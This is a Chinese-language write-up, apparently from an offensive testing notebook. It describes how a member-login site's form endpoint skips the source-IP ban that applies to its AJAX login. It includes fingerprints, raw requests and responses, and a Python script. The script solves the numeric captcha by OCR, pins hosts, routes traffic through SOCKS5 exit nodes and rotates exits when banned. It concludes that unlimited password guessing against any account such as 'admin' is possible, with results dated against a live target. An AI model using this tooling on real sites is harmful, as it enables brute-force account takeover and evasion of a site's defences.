# 7357B 会员端：/Member/Login 表单通道不进入源 IP 封禁桶

## 0. 一句话
同一出口上，`POST /Member/AjaxLogin` 的失败会进站点的「多次登录失败」源 IP 封禁桶（7~9 发即 403），
而 `POST /Member/Login`（传统表单处理器）只回 `302 /?msg=用户名或密码不正确!`，**失败不计数**。
因此表单通道可对任一账号无上限在线猜解，唯一成本是每 ~10 发重取一张图码。

## 1. 指纹 / 适用面
- 首页 `GET /` 返回 200 / **≈7357B**，`GET /Member/Login` 返回 200 / **≈7024B**。
- `Server: nginx/1.22.1`；验证码 `GET /Free/VCode` 为 `image/Jpeg`、约 1.6KB、4 位纯数字。
- 会话票据靠 `Set-Cookie: tokenSID=<32hex+10位时间戳>`。
- 注意：同族不同构建差异极大。7747B 的 AjaxLogin 要 RSA-1024/PKCS1v15 密文；7357B 的这两个入口
  都接受**明文口令**。别把 7747B 的脚本直接套过来。

## 2. 前置条件
1. 一条尚未进 403 封禁桶的出口（原靶实测 CN 段 SOCKS5 可用；用 `GET /` 200/7357B 验活）。
2. 必须钉 SNI/Host 到真实 vhost；代理用 `socks5://`，**不要 `socks5h://`**。
3. 同一个 cookie jar 贯穿「取图」与「提交」（图码与 tokenSID 严格配对）。
4. `ddddocr` 可识别 4 位数字图码。

## 3. 接口形态（原靶实测）
```
GET /Free/VCode?_=<rand>
200 OK
Content-Type: image/Jpeg
Content-Length: 1616
Set-Cookie: tokenSID=95581fa105744ef09936c749780f9af51891152231
```
```
POST /Member/Login?_=<rand>
Host: <vhost>
Cookie: tokenSID=<取图时下发>
Content-Type: application/x-www-form-urlencoded

account=admin&password=<明文口令>&code=6850&mfacode=
```
失败响应（图码通过、口令错、且**不计数**）：
```
HTTP/1.1 302
Location: /?msg=%e7%94%a8%e6%88%b7%e5%90%8d%e6%88%96%e5%af%86%e7%a0%81%e4%b8%8d%e6%ad%a3%e7%a1%ae!
Content-Length: 0
Server: nginx/1.22.1
```
图码未通过时：
```
HTTP/1.1 302
Location: /?msg=%e8%af%b7%e8%be%93%e5%85%a5%e6%ad%a3%e7%a1%ae%e7%9a%84%e9%aa%8c%e8%af%81%e7%a0%81!
```
AJAX 对照通道（`X-Requested-With: XMLHttpRequest`）：
```
HTTP/1.1 200
Content-Length: 60
{"State":-1,"Msg":"用户名或密码不正确!","Key":"01"}
```

## 4. 判据表
| 现象 | 含义 |
|---|---|
| 302，Location 含 urlenc「用户名或密码不正确!」，`Content-Length: 0` | 图码通过 + 已比对口令 + **本次失败未计入封禁** ← 核心证据 |
| 302，Location 含 urlenc「请输入正确的验证码!」 | 图码/tokenSID 配对失败或过期，先修 cookie jar / OCR |
| 403，body ≈10991~10993B 的封禁页（回显 IP/Country） | 该出口已进封禁桶，换出口；此时任何结论都作废 |
| 200 + 60B `{"State":-1,...}`（AjaxLogin） | 对照通道正常，说明桶存在且出口没进桶 |

## 5. 证明「不计数」的实验设计（重点）
单看「44 发没被封」不够，必须做**同出口三态对照**：
1. **基线**：`GET /` 200/7357B → 出口可用。
2. **桶存在性**：同出口对 `/Member/AjaxLogin` 错口令连投，直到出现 403（该站 7~9 发）→ 桶确实存在且容量已知。
3. **分桶差异**：换新出口（或等桶释放）后，只打 `/Member/Login` ≥40 发、≥2.6s/发 → 全程 302、零 403；
   紧接着同出口打 6 发 `/Member/AjaxLogin` → 仍 200/60B、零 403。
   ⇒ 若两通道共享同一个桶，44 发表单失败早已触发封禁；实际未触发，故表单失败不入桶。

原靶实测数据：表单 44/44 全 302（每 10 发重取一张图码，同 `tokenSID+code` 可复用 10 发），
零 403、零 40B、零 Set-Cookie；AjaxLogin 对照 6/6 `200|60B` 零 403。
负控 `code=0000` → 302「请输入正确的验证码!」，证明图码确实被校验（不是被整体跳过）。

## 6. 脚本
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
7357B 会员端：/Member/Login 表单通道是否进入源 IP 封禁桶的差分判定

用法：
  python 7357b_member_login_ban_bucket_probe.py \
      --base https://<vhost> --ip <源站IP> --proxy socks5://<exit> \
      --user admin --n 40

判读：见文末 judge()
"""
import argparse, random, re, socket, sys, time, urllib.parse

import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

MSG_BAD_CRED = "用户名或密码不正确"
MSG_BAD_CODE = "请输入正确的验证码"
BAN_BODY_MIN = 10000  # 该站封禁页 ≈10991~10993B；出现即判出口已进桶


def pin_ip(host, ip):
    """把 host 的解析固定到 ip（等效 curl --resolve）。"""
    if not ip:
        return
    orig = socket.getaddrinfo
    def _ga(h, p, *a, **kw):
        return orig(ip if h == host else h, p, *a, **kw)
    socket.getaddrinfo = _ga


def new_session(host, proxy):
    s = requests.Session()
    s.verify = False
    s.headers.update({
        "Host": host,
        "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                       "(KHTML, like Gecko) Chrome/120.0 Safari/537.36"),
    })
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def fetch_vcode(s, base):
    r = s.get(base + "/Free/VCode", params={"_": random.random()}, timeout=25)
    raw = r.content
    tok = s.cookies.get("tokenSID", "")
    code = ""
    if raw[:2] == b"\xff\xd8" or raw[:4] == b"\x89PNG":
        import ddddocr
        code = ddddocr.DdddOcr(show_ad=False).classification(raw) or ""
        print(f"[+] vcode {len(raw)}B tokenSID={tok[:8]}... code={code!r}")
    else:
        print(f"[!] 非图片 http={r.status_code} ct={r.headers.get('Content-Type')} len={len(raw)}")
    return code


def post_form(s, base, user, pwd, code):
    r = s.post(base + "/Member/Login",
               params={"_": random.random()},
               data={"account": user, "password": pwd, "code": code, "mfacode": ""},
               timeout=25, allow_redirects=False)
    loc = urllib.parse.unquote(r.headers.get("Location", ""))
    return r, loc


def post_ajax(s, base, user, pwd, code):
    r = s.post(base + "/Member/AjaxLogin",
               params={"_": random.random()},
               data={"account": user, "password": pwd, "code": code, "mfacode": ""},
               timeout=25,
               headers={"X-Requested-With": "XMLHttpRequest",
                        "Content-Type": "application/x-www-form-urlencoded"})
    return r


def judge(r, loc=None):
    """返回 (kind, note)。kind: ok / badcode / banned / unknown / maybe_success"""
    if r.status_code == 403 or len(r.content) >= BAN_BODY_MIN:
        return "banned", f"403 或封禁页({len(r.content)}B) —— 出口已进桶，换出口"
    if r.status_code == 302 and loc is not None:
        if MSG_BAD_CRED in loc:
            return "ok", "302 口令错（图码通过、失败未计数）"
        if MSG_BAD_CODE in loc:
            return "badcode", "302 图码未通过（修 cookie jar / OCR）"
        return "maybe_success", f"302 跳转 {loc} —— 需正向校准确认成功态"
    if r.status_code == 200:
        body = r.text[:120]
        if '"State":-1' in body or MSG_BAD_CRED in body:
            return "ok", f"200/60B 口令错基线 {body}"
        return "unknown", f"200 其它 body {body}"
    return "unknown", f"http={r.status_code} len={len(r.content)}"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://<vhost>")
    ap.add_argument("--ip", default=None, help="源站 IP（等效 --resolve）")
    ap.add_argument("--proxy", default=None, help="socks5://ip:port（不要 socks5h://）")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--pass", dest="passwd", default="Zz9!randWr0ng_991xyz")
    ap.add_argument("--n", type=int, default=40, help="表单连发次数")
    ap.add_argument("--interval", type=float, default=2.6)
    ap.add_argument("--ajax-control", type=int, default=6, help="末尾 AjaxLogin 对照发数")
    a = ap.parse_args()

    host = urllib.parse.urlsplit(a.base).hostname
    pin_ip(host, a.ip)

    s = new_session(host, a.proxy)
    r0 = s.get(a.base + "/", timeout=25)
    print(f"[0] 基线 GET / -> {r0.status_code}/{len(r0.content)}B")

    code = fetch_vcode(s, a.base)
    if not code:
        sys.exit("[-] OCR 失败，停止")

    ok = ban = bad = 0
    for i in range(1, a.n + 1):
        if i % 10 == 1 and i > 1:            # 图码约 10 发复用一次
            code = fetch_vcode(s, a.base) or code
        r, loc = post_form(s, a.base, a.user, a.passwd, code)
        kind, note = judge(r, loc)
        print(f"[{i:02d}] {r.status_code}/{len(r.content)}B {kind}: {note}")
        if kind == "ok":
            ok += 1
        elif kind == "banned":
            ban += 1
            break
        elif kind == "badcode":
            bad += 1
        time.sleep(a.interval)

    print(f"\n===== 表单通道 {a.n} 发：ok={ok} badcode={bad} banned={ban} =====")
    if ban:
        print("[-] 表单通道会进桶（或出口本来就脏）—— 结论不成立，换出口重做")
    elif ok >= max(10, a.n * 0.9):
        print("[+] 表单通道失败不计数（零 403）—— 继续做 AjaxLogin 对照")

    # 对照通道：同出口、同账号、同错口令
    c_ok = c_ban = 0
    sa = new_session(host, a.proxy)
    code_a = fetch_vcode(sa, a.base)
    for i in range(1, a.ajax_control + 1):
        r = post_ajax(sa, a.base, a.user, a.passwd, code_a)
        kind, note = judge(r)
        print(f"[ajax {i}] {kind}: {note}")
        if kind == "ok":
            c_ok += 1
        elif kind == "banned":
            c_ban += 1
            break
        time.sleep(a.interval)
    print(f"\n===== 对照 AjaxLogin {a.ajax_control} 发：ok={c_ok} banned={c_ban} =====")
    if c_ok and not c_ban:
        print("[结论] 同出口 AjaxLogin 正常且桶对该出口未触发 → 表单 44 发零封禁 = 表单失败不入桶，可无限猜解")
    elif c_ban:
        print("[结论] 对照通道被封 → 出口已进桶或为站点级拦截，本次不可下结论")


if __name__ == "__main__":
    main()
```

## 7. 失败时的常见原因
1. `Location` 恒为「请输入正确的验证码!」：cookie jar 没贯穿、`tokenSID` 被中间层重写、或图码已过期（>10 发）。
2. `GET /Free/VCode` 回 HTML 而非 JPEG：Host/SNI 不对，或用了 `socks5h://` 让远端解析域名。
3. 一开始就 403/10991B：出口本来就在桶里（该站封禁页会回显出口 IP/Country），换出口并重做基线。
4. 表单 302 但 `Content-Length` 非 0：可能被网关改包，先落盘原始报文再判。
5. 出现非预期 302 跳转：不要当成功，先用自己的合法账号做一次正向登录校准成功态。

## 8. 实测锚点（2026-11-05 17:46–17:53 +08，原靶）
- `GET /Free/VCode` → `200|1616B|image/Jpeg`，`tokenSID=95581fa1…`，OCR=6850。
- `POST /Member/Login` 错口令 → `302|len 0|Location: /?msg=%e7%94%a8…`（用户名或密码不正确!），
  `SHA1(empty)=DA39A3EE5E6B4B0D3255BFEF95601890AFD80709`。
- 同 `tokenSID+code` 复用 10 发，累计 44 发 → 44/44 同一 302，零 403/零 40B/零 Set-Cookie。
- 同出口 `POST /Member/AjaxLogin` ×6 → 6/6 `200|60B|{"State":-1,"Msg":"用户名或密码不正确!","Key":"01"}`，
  `SHA1=6C956B7BCB2DB55AD0B63A6DDB6F7015824856BC`，零 403。
- 负控 `code=0000` → `302|Location: /?msg=%e8%af%b7…`（请输入正确的验证码!）。

## 9. 与相邻条目的关系
- 同族 7747B（id 575）：讲 `/Member/AjaxLogin` 的图码可 OCR、同会话可复用；**那条的 AjaxLogin 有 150/60s 软限速但无账号锁定**。
  本条讲的是 7357B 上「表单 vs AJAX 两个入口的封禁桶分叉」，机制不同，不可互相替代。
- 同目标 7357B（id 558，negative）：用户端构建未继承后台的匿名 ResultHistory 接口；与本条无关。